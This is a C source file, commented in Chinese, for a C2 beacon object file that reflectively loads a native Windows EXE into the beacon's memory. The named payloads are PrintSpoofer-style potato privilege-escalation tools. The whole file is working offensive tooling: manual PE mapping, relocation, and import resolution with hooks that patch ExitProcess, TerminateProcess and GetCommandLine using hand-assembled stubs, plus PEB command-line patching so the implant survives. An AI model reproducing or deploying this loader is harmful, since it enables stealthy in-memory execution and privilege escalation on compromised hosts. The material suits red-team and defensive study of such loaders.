// ============================================================================
// pe_run.c — 在内存里加载并运行一个**原生** PE（EXE）
// ============================================================================
// 用途： potato-kit 的"直接用上游二进制"路线 —— 上游的 PrintSpoofer.exe /
//       JuicyPotatoNG.exe / RoguePotato.exe 等都是原生 C++ 程序，不需要 CLR，
//       直接映射进信标进程就能跑（和 CS 里 execute-assembly 的思路一样）。
//
// 参数（由 axs 用 ax.bof_pack("bytes,wstr", [...]) 传入）：
//   bytes  pe      —— EXE 文件内容（axs 侧用 ax.encode_file("base64", path) 转 base64）
//   wstr   cmdline —— 给该 EXE 的命令行（改写 PEB 的 ProcessParameters->CommandLine）
//
// 编译（COFF）：
//   x86_64-w64-mingw32-gcc -c -Os -fno-builtin -fno-stack-protector \
//        -fno-asynchronous-unwind-tables -fno-unwind-tables -fno-ident \
//        -o pe_run.x64.o pe_run.c
//
// 限制：不支持 .NET(C#) 的 EXE（SweetPotato / GodPotato）—— 需要 CLR 宿主，另做。
// ============================================================================

#include <windows.h>

typedef struct {
    char* original;
    char* buffer;
    int   size;
    int   length;
} datap;

DECLSPEC_IMPORT void  BeaconDataParse(datap* parser, char* buffer, int size);
DECLSPEC_IMPORT char* BeaconDataExtract(datap* parser, int* size);
DECLSPEC_IMPORT void  BeaconPrintf(int type, const char* fmt, ...);

#define CALLBACK_OUTPUT 0x0
#define CALLBACK_ERROR  0x0d

DECLSPEC_IMPORT LPVOID  WINAPI KERNEL32$VirtualAlloc(LPVOID, SIZE_T, DWORD, DWORD);
DECLSPEC_IMPORT HANDLE  WINAPI KERNEL32$CreateFileA(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
DECLSPEC_IMPORT DWORD   WINAPI KERNEL32$GetEnvironmentVariableA(LPCSTR, LPSTR, DWORD);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$SetStdHandle(DWORD, HANDLE);
DECLSPEC_IMPORT HMODULE WINAPI KERNEL32$LoadLibraryA(LPCSTR);
DECLSPEC_IMPORT FARPROC WINAPI KERNEL32$GetProcAddress(HMODULE, LPCSTR);
DECLSPEC_IMPORT HANDLE  WINAPI KERNEL32$CreateThread(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
DECLSPEC_IMPORT DWORD   WINAPI KERNEL32$GetLastError(void);
DECLSPEC_IMPORT DWORD   WINAPI KERNEL32$WaitForSingleObject(HANDLE, DWORD);
DECLSPEC_IMPORT BOOL    WINAPI KERNEL32$GetExitCodeThread(HANDLE, LPDWORD);
DECLSPEC_IMPORT void    WINAPI KERNEL32$ExitThread(DWORD);
DECLSPEC_IMPORT LPWSTR  WINAPI KERNEL32$GetCommandLineW(void);
DECLSPEC_IMPORT LPSTR   WINAPI KERNEL32$GetCommandLineA(void);

// ---------------------------------------------------------------------------
static int eqstr(const char* a, const char* b)
{
    if (!a || !b) return 0;
    while (*a && *b) { if (*a != *b) return 0; a++; b++; }
    return *a == *b;
}

static void copybytes(void* dst, const void* src, unsigned n)
{
    unsigned char* d = (unsigned char*)dst;
    const unsigned char* s = (const unsigned char*)src;
    for (unsigned i = 0; i < n; i++) d[i] = s[i];
}

// EXE 的 CRT 用 GetCommandLineA/W 拿参数；Windows 把命令行缓存在内核基里，改写 PEB 的
// ProcessParameters->CommandLine 并不会让 GetCommandLine 返回新值（实测）。
// 所以直接在导入表里把这两个 API 换成我们的桩，返回我们准备好的字符串。
static char*   g_cmdA = NULL;
static wchar_t* g_cmdW = NULL;
static char* WINAPI GetCommandLineAStub(void) { return g_cmdA ? g_cmdA : ""; }
static wchar_t* WINAPI GetCommandLineWStub(void) { return g_cmdW ? g_cmdW : L""; }

// EXE 里 exit() 会调 ExitProcess —— 在信标进程里那会把整个 beacon 干掉。
// 把导入表里的 ExitProcess 指到本桩，改成 ExitThread：只结束我们开的那个线程。
/* 这些桩必须放在**不属于 BOF 映像**的内存里：信标在 go() 返回后会释放 BOF 的代码内存，
   如果 EXE 的 IAT 还指着 BOF 里的函数，它一调 GetCommandLine 就崩（本地假 C2 实测）。
   所以用 VirtualAlloc 单独开一小段，写死几条机器码。 */
static BYTE* g_exitStub = NULL;
static BYTE* MakeRetStub(void* val)
{
    BYTE* p = (BYTE*)KERNEL32$VirtualAlloc(NULL, 16, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!p) return NULL;
    p[0] = 0x48; p[1] = 0xB8;                       /* mov rax, imm64 */
    *(unsigned long long*)(p + 2) = (unsigned long long)val;
    p[10] = 0xC3;                                   /* ret */
    return p;
}
/* PrintSpoofer 这类动态 CRT 的 exe 退出走的是 TerminateProcess(GetCurrentProcess(), code)，
   不是 ExitProcess。不拦它 → CRT 一返回就把整个 beacon 干掉（本地实测 agent 退出码 0）。
   桩：rcx==-1（当前进程伪句柄）时改成 ExitThread(edx)；否则跳回真正的 TerminateProcess。 */
static BYTE* MakeTermStub(void* realFn)
{
    HMODULE hk = KERNEL32$LoadLibraryA("kernel32.dll");
    void* pExitThread = (void*)KERNEL32$GetProcAddress(hk, "ExitThread");
    BYTE* p = (BYTE*)KERNEL32$VirtualAlloc(NULL, 48, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!p || !pExitThread || !realFn) return NULL;
    int o = 0;
    p[o++] = 0x48; p[o++] = 0x83; p[o++] = 0xF9; p[o++] = 0xFF;   /* cmp rcx, -1 */
    p[o++] = 0x75; p[o++] = 0x0E;                                 /* jne +14 */
    p[o++] = 0x89; p[o++] = 0xD1;                                 /* mov ecx, edx */
    p[o++] = 0x48; p[o++] = 0xB8;
    *(unsigned long long*)(p + o) = (unsigned long long)pExitThread; o += 8;
    p[o++] = 0xFF; p[o++] = 0xE0;                                 /* jmp rax */
    p[o++] = 0x48; p[o++] = 0xB8;
    *(unsigned long long*)(p + o) = (unsigned long long)realFn; o += 8;
    p[o++] = 0xFF; p[o++] = 0xE0;                                 /* jmp rax */
    return p;
}

static BYTE* MakeExitStub(void)
{
    if (g_exitStub) return g_exitStub;
    HMODULE hk = KERNEL32$LoadLibraryA("kernel32.dll");
    void* pExitThread = (void*)KERNEL32$GetProcAddress(hk, "ExitThread");
    if (!pExitThread) return NULL;
    BYTE* p = (BYTE*)KERNEL32$VirtualAlloc(NULL, 16, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!p) return NULL;
    p[0] = 0x48; p[1] = 0xB8;                       /* mov rax, imm64 */
    *(unsigned long long*)(p + 2) = (unsigned long long)pExitThread;
    p[10] = 0x31; p[11] = 0xC9;                     /* xor ecx, ecx */
    p[12] = 0xFF; p[13] = 0xE0;                     /* jmp rax */
    g_exitStub = p;
    return p;
}

static void ExitProcessStub(unsigned int code)
{
    (void)code;
    KERNEL32$ExitThread(0);
}

// ---------------------------------------------------------------------------
typedef struct { USHORT Length; USHORT MaximumLength; PWSTR Buffer; } USTR;

void go(char* args, int len)
{
    datap parser;
    BeaconDataParse(&parser, args, len);

    int peLen = 0;
    char* pe = BeaconDataExtract(&parser, &peLen);
    int wlen = 0;
    char* wcmd = BeaconDataExtract(&parser, &wlen);   // UTF-16 命令行（可空）

    if (!pe || peLen < 0x40 || pe[0] != 'M' || pe[1] != 'Z') {
        BeaconPrintf(CALLBACK_ERROR, "pe_run: not a PE image (len=%d)\n", peLen);
        return;
    }

    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)pe;
    if ((int)dos->e_lfanew <= 0 || (int)dos->e_lfanew + 0x100 > peLen) {
        BeaconPrintf(CALLBACK_ERROR, "pe_run: bad e_lfanew\n");
        return;
    }
    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)(pe + dos->e_lfanew);
    if (nt->Signature != 0x00004550) {
        BeaconPrintf(CALLBACK_ERROR, "pe_run: bad PE signature\n");
        return;
    }

    DWORD magic = nt->OptionalHeader.Magic;
    DWORD imageSize = nt->OptionalHeader.SizeOfImage;
    DWORD headersSize = nt->OptionalHeader.SizeOfHeaders;
    ULONGLONG prefBase = (ULONGLONG)nt->OptionalHeader.ImageBase;
    DWORD entryRva = nt->OptionalHeader.AddressOfEntryPoint;

#ifdef _WIN64
    if (magic != 0x20b) { BeaconPrintf(CALLBACK_ERROR, "pe_run: not PE32+ (magic=0x%lx)\n", magic); return; }
    if (nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) { BeaconPrintf(CALLBACK_ERROR, "pe_run: machine=0x%x (need x64)\n", nt->FileHeader.Machine); return; }
#else
    if (magic != 0x10b) { BeaconPrintf(CALLBACK_ERROR, "pe_run: not PE32 (magic=0x%lx)\n", magic); return; }
    if (nt->FileHeader.Machine != IMAGE_FILE_MACHINE_I386) { BeaconPrintf(CALLBACK_ERROR, "pe_run: machine=0x%x (need x86)\n", nt->FileHeader.Machine); return; }
#endif

    // 先尝试按 PreferredBase 分配（省掉重定位），失败再换任意地址
    BYTE* base = (BYTE*)KERNEL32$VirtualAlloc((LPVOID)prefBase, imageSize,
                                              MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!base)
        base = (BYTE*)KERNEL32$VirtualAlloc(NULL, imageSize,
                                           MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!base) {
        BeaconPrintf(CALLBACK_ERROR, "pe_run: VirtualAlloc(%lu) failed (%lu)\n", imageSize, KERNEL32$GetLastError());
        return;
    }

    // 1) 头 + 各段
    copybytes(base, pe, headersSize);
    IMAGE_SECTION_HEADER* sec = IMAGE_FIRST_SECTION(nt);
    for (unsigned i = 0; i < nt->FileHeader.NumberOfSections; i++, sec++) {
        if (sec->SizeOfRawData == 0 || sec->PointerToRawData == 0) continue;
        DWORD raw = sec->SizeOfRawData;
        if ((int)sec->PointerToRawData + (int)raw > peLen) raw = (DWORD)(peLen - sec->PointerToRawData);
        copybytes(base + sec->VirtualAddress, pe + sec->PointerToRawData, raw);
    }

    // 2) 重定位（delta != 0 时）
    ULONGLONG delta = (ULONGLONG)base - prefBase;
    IMAGE_DATA_DIRECTORY* dir = nt->OptionalHeader.DataDirectory;
    if (delta != 0 && dir[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress &&
        dir[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size) {
        BYTE* rel = base + dir[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress;
        DWORD left = dir[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size;
        while (left > 8) {
            DWORD pageRva = *(DWORD*)rel;
            DWORD blockSize = *(DWORD*)(rel + 4);
            if (blockSize < 8 || blockSize > left) break;
            WORD* ent = (WORD*)(rel + 8);
            DWORD cnt = (blockSize - 8) / 2;
            for (DWORD j = 0; j < cnt; j++) {
                DWORD type = ent[j] >> 12;
                DWORD off = ent[j] & 0x0FFF;
                BYTE* target = base + pageRva + off;
                if (type == IMAGE_REL_BASED_DIR64)
                    *(ULONGLONG*)target += delta;
                else if (type == IMAGE_REL_BASED_HIGHLOW)
                    *(DWORD*)target += (DWORD)delta;
#ifdef _WIN64
                else if (type == IMAGE_REL_BASED_HIGH)
                    *(WORD*)target += (WORD)((delta >> 16) & 0xFFFF);
#endif
            }
            left -= blockSize;
            rel += blockSize;
        }
    }

    // 5) 准备命令行缓冲（GetCommandLineA/W 的桩会返回它们）；PEB 的改写只是附带的
    if (wcmd && wlen > 2) {
        g_cmdW = (wchar_t*)KERNEL32$VirtualAlloc(NULL, wlen + 16, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        g_cmdA = (char*)KERNEL32$VirtualAlloc(NULL, wlen + 16, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (g_cmdW) {
            wchar_t* src = (wchar_t*)wcmd;
            int i = 0;
            for (; i < (int)(wlen / 2) && src[i]; i++) {
                g_cmdW[i] = src[i];
                if (g_cmdA) g_cmdA[i] = (src[i] < 128) ? (char)src[i] : '?';
            }
            g_cmdW[i] = 0;
            if (g_cmdA) g_cmdA[i] = 0;
        }

#ifdef _WIN64
        BYTE* peb = (BYTE*)__readgsqword(0x60);
#else
        BYTE* peb = (BYTE*)__readfsdword(0x30);
#endif
        BYTE* pp = *(BYTE**)(peb + 0x20);            // PEB->ProcessParameters
        USTR* cl = (USTR*)(pp + (sizeof(void*) == 8 ? 0x70 : 0x40));
        /* 注意：必须指向我们自己的副本 g_cmdW，不能指向 BOF 的参数内存——
           go() 返回后 beacon 会释放那块内存，PrintSpoofer 线程随后读命令行就是垃圾。
           本地假 C2 实测：host 宿主里能跑通，信标里失败，就是这条。 */
        if (g_cmdW) {
            int gl = 0; while (g_cmdW[gl]) gl++;
            cl->Buffer = g_cmdW;
            cl->Length = (USHORT)(gl * 2);
            cl->MaximumLength = (USHORT)((gl + 1) * 2);
        } else {
            cl->Buffer = (PWSTR)wcmd;
            cl->Length = (USHORT)(wlen - 2);
            cl->MaximumLength = (USHORT)wlen;
        }
        /* 绝不要改 PEB->ImageBaseAddress！PrintSpoofer 成功后信标继续跑，它自己的 GetModuleHandle(NULL) /
           GetModuleFileName 要拿回自己的映像基址；被我们改成映射后的 EXE 基址 → beacon 后续崩溃/断连。
           实测：窗口弹出来了（CreateProcessAsUser 成功），但 C2 随即断线，就是这条。 */
        /* 实测：GetCommandLineW 返回进程启动时缓存的缓冲，改 PEB 的指针/长度无效。
           所以把它指向的那块内存**原地覆盖**成我们的命令行（放得下才覆盖，否则截断）。 */
        /* 同样处理 ANSI 版缓存（msvcrt 的 __getmainargs 走它） */
        { LPSTR cura = KERNEL32$GetCommandLineA();
          if (cura && g_cmdA) {
              int capa = 0; while (cura[capa]) capa++;
              int na = 0; while (g_cmdA[na]) na++;
              int ma = (na < capa) ? na : capa;
              for (int k = 0; k < ma; k++) cura[k] = g_cmdA[k];
              cura[ma] = 0;
          } }
        { LPWSTR cur = KERNEL32$GetCommandLineW();
          if (cur && g_cmdW) {
              int cap = 0; while (cur[cap]) cap++;
              int n = 0; while (g_cmdW[n]) n++;
              int m = (n < cap) ? n : cap;
              for (int k = 0; k < m; k++) cur[k] = g_cmdW[k];
              cur[m] = 0;
          } }

        BeaconPrintf(CALLBACK_OUTPUT, "pe_run: cmdline patched (%d bytes)\n", wlen);
    }

    /* 诊断：把 stdout/stderr 重定向到 %TEMP%\\perun_out.txt，方便看被加载 EXE 的输出 */
    {
        char tmp[260]; DWORD tn = KERNEL32$GetEnvironmentVariableA("TEMP", tmp, sizeof(tmp));
        BeaconPrintf(CALLBACK_OUTPUT, "pe_run: env TEMP len=%lu\n", (unsigned long)tn);
        if (tn > 0 && tn + 24 < sizeof(tmp)) {
            int k = 0; while (tmp[k]) k++;
            const char* suf = "\\perun_out.txt";
            for (int j = 0; suf[j]; j++) tmp[k++] = suf[j];
            tmp[k] = 0;
            typedef HANDLE (WINAPI *pCreateFileA)(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
            HMODULE hk32 = KERNEL32$LoadLibraryA("kernel32.dll");
            pCreateFileA pCf = (pCreateFileA)KERNEL32$GetProcAddress(hk32, "CreateFileA");
            HANDLE hf = pCf ? pCf(tmp, GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE,
                                  NULL, CREATE_ALWAYS, 0, NULL) : INVALID_HANDLE_VALUE;
            BeaconPrintf(CALLBACK_OUTPUT, "pe_run: pCf=%p\n", (void*)pCf);
            BeaconPrintf(CALLBACK_OUTPUT, "pe_run: TEMP len=%lu path=%s hf=%p err=%lu\n", (unsigned long)tn, tmp, (void*)hf, (unsigned long)KERNEL32$GetLastError());
            if (hf != INVALID_HANDLE_VALUE) {
                KERNEL32$SetStdHandle(STD_OUTPUT_HANDLE, hf);
                KERNEL32$SetStdHandle(STD_ERROR_HANDLE, hf);
            }
        }
    }

    // 3) 导入表：解析并修正 IAT（ExitProcess 打桩）
    int fixed = 0, failed = 0;
    DWORD impRva = dir[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress;
    if (impRva) {
        IMAGE_IMPORT_DESCRIPTOR* imp = (IMAGE_IMPORT_DESCRIPTOR*)(base + impRva);
        while (imp->Name) {
            const char* dllname = (const char*)(base + imp->Name);
            HMODULE h = KERNEL32$LoadLibraryA(dllname);
            if (!h) { failed++; imp++; continue; }
            ULONG_PTR* thunk = (ULONG_PTR*)(base + (imp->FirstThunk ? imp->FirstThunk : imp->OriginalFirstThunk));
            ULONG_PTR* names = imp->OriginalFirstThunk ? (ULONG_PTR*)(base + imp->OriginalFirstThunk) : thunk;
            for (unsigned i = 0; names[i]; i++) {
                if (names[i] & (ULONG_PTR)~(ULONG_PTR)0x7FFFFFFF) {
                    // 按序号导入
                    thunk[i] = (ULONG_PTR)KERNEL32$GetProcAddress(h, (LPCSTR)(names[i] & 0xFFFF));
                } else {
                    const char* fname = (const char*)(base + (names[i] & 0x7FFFFFFF) + 2);
                    if (eqstr(fname, "GetCommandLineA") && g_cmdA)
                        thunk[i] = (ULONG_PTR)MakeRetStub(g_cmdA);
                    else if (eqstr(fname, "GetCommandLineW") && g_cmdW)
                        thunk[i] = (ULONG_PTR)MakeRetStub(g_cmdW);
                    else if (eqstr(fname, "ExitProcess"))
                        thunk[i] = (ULONG_PTR)MakeExitStub();
                    else if (eqstr(fname, "TerminateProcess"))
                        thunk[i] = (ULONG_PTR)MakeTermStub((void*)KERNEL32$GetProcAddress(h, "TerminateProcess"));
                    else
                        thunk[i] = (ULONG_PTR)KERNEL32$GetProcAddress(h, fname);
                }
                if (thunk[i]) fixed++; else failed++;
            }
            imp++;
        }
    }

    // 4) TLS 回调（若有）
    DWORD tlsRva = dir[IMAGE_DIRECTORY_ENTRY_TLS].VirtualAddress;
    if (tlsRva) {
        IMAGE_TLS_DIRECTORY* tls = (IMAGE_TLS_DIRECTORY*)(base + tlsRva);
        if (tls->AddressOfCallBacks) {
            ULONGLONG* cb = (ULONGLONG*)tls->AddressOfCallBacks;
            for (int i = 0; cb[i] && i < 8; i++) {
                typedef void (WINAPI *pfnTls)(PVOID, DWORD, PVOID);
                ((pfnTls)cb[i])((PVOID)base, DLL_PROCESS_ATTACH, NULL);
            }
        }
    }

    // 6) 起线程跑入口点
    if (!entryRva) {
        BeaconPrintf(CALLBACK_ERROR, "pe_run: no entry point (DLL? not supported)\n");
        return;
    }
    DWORD tid = 0;
    HANDLE hThr = KERNEL32$CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)(base + entryRva),
                                        NULL, 0, &tid);
    if (!hThr) {
        BeaconPrintf(CALLBACK_ERROR, "pe_run: CreateThread failed (%lu)\n", KERNEL32$GetLastError());
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT,
                 "pe_run: ok(v2) base=%p size=%lu entry=%p tid=%lu imports_ok=%d imports_bad=%d reloc=%d\n",
                 base, imageSize, base + entryRva, tid, fixed, failed, delta != 0);
    /* 诊断：等 1.5 秒看入口线程是「立刻退出」还是「还在跑」——区分没跑起来 vs 卡在里面 */
    {
        DWORD wr = KERNEL32$WaitForSingleObject(hThr, 1500);
        if (wr == WAIT_OBJECT_0) {
            DWORD code = 0xFFFFFFFF;
            KERNEL32$GetExitCodeThread(hThr, &code);
            BeaconPrintf(CALLBACK_OUTPUT, "pe_run: entry thread exited code=0x%lx\n", (unsigned long)code);
        } else {
            BeaconPrintf(CALLBACK_OUTPUT, "pe_run: entry thread still running after 1.5s\n");
        }
    }
}

